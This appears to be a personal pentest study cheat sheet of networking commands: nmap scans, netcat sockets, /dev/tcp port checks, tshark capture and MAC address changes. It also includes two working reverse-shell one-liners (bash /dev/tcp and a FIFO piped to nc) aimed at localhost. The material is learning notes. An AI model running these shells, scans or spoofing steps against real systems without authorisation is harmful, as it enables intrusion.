## Networking
### Basics
```bash
apt install net-tools traceroute -y
ping -c 2 [ip]
ftp [ip] [port]
tracepath -b -n -l 1 [host]
traceroute -q 1 -n [host]
ss -ntlp
nmap -v -sV -T5 -p 21,22,80 [host]
```
### Simple process socket
```bash
# using netcat, options -l listen and -p source port
# open socket
nc -lp 4005
# connection options
nc localhost 4005
telnet localhost 4005
```
### Basic Scans
- [all scans](https://github.com/GustavoViniciusdeMorais/Hacking_Studies/blob/virtual-network/tutorials/pentest/all_scans.md)
```bash
nmap -sV --script http-title -p 80 localhost
nslookup scanme.nmap.org
nc -v localhost 8081 -w 1
```
### Reverse shell dev/tcp
```bash
nc -vlnp 4444
# connect to the attacker from other terminal linux
bash -i >& /dev/tcp/localhost/4444 0>&1

timeout 0.5 echo 2>/dev/null < /dev/tcp/localhost/80 && echo "open" || echo "closed"

timeout 0.5 echo < /dev/tcp/localhost/80 && echo "open" || echo "closed"
```
### Reverse shell FIFO
```bash
mkfifo /tmp/gustavo
ls -lh /tmp/

cat /tmp/gustavo | /bin/sh -i 2>&1 | nc -l localhost 4444 > /tmp/gustavo

nc localhost 4444

ls -lh /tmp/
```
### Tshark http
```bash
# i is interface
# Y is the grep term
tshark -i lo -Y "http"
```
### Change NIC
```bash
NIC="eth0"
ip link show $NIC
ip link set dev $NIC down
ip link set dev $NIC address 00:11:22:33:44:55
ip link set dev $NIC up
```
